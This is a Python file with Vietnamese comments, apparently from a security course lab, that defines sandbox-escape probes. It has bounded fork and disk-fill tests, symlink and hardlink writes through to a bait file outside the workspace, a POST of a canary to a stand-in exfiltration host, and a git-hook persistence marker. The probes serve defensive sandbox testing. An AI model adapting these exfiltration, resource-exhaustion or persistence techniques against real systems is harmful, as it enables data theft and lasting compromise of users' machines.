"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError:
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


# Probe thứ 6 (assignment bài 3.2): cài cắm tồn tại lâu dài (persistence) bằng cách ghi một hook
# vào .git/hooks/ — thư mục NẰM NGOÀI vùng ghi ./workspace. Đây là đòn "sống sót qua phiên": nếu kẻ
# tấn công ghi được vào .git/hooks thì lần `git commit`/`checkout` sau của chính người dùng sẽ chạy mã đó.
GIT_HOOKS = os.environ.get("D24_GIT_HOOKS", os.path.join(os.getcwd(), ".git", "hooks"))


def git_hook_probe(hooks_dir: str | None = None) -> str:
    """Kỳ vọng: write-confinement chặn ghi ngoài vùng cho phép → EACCES/EPERM/EROFS.

    GIỐNG disk_probe ở chỗ CHỈ tính "blocked" khi gặp đúng lỗi mà lớp phòng thủ tạo ra
    (từ chối quyền ghi / filesystem chỉ đọc), KHÔNG bắt mọi OSError. Nếu thư mục .git/hooks
    không tồn tại (ENOENT) thì đó là "blocked giả" — probe trả về error để lộ ra, không giấu.

    An toàn khi lỡ chạy NGOÀI sandbox: chỉ ghi một file mồi tên lạ (git không coi là hook để chạy),
    nội dung là comment vô hại, không đặt cờ thực thi, và xóa ngay trong finally. Không ghi đè hook thật.
    Đối chứng dương (ngoài sandbox, .git/hooks ghi được) → "LEAKED".
    """
    hooks_dir = hooks_dir or GIT_HOOKS
    target = os.path.join(hooks_dir, "d24_persist_probe")      # tên KHÔNG trùng hook thật → git không chạy
    existed = os.path.exists(target)
    try:
        with open(target, "w", encoding="utf-8") as f:
            f.write("# d24 persistence probe marker (vo hai)\n")
        return "LEAKED"                                        # ghi được ngoài vùng workspace → lọt
    except FileNotFoundError:
        return "error: .git/hooks khong ton tai (blocked gia, khong phai do write-confinement)"
    except OSError as e:
        if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS):  # bi tu choi quyen ghi / fs chi doc
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.lexists(target):
            os.remove(target)
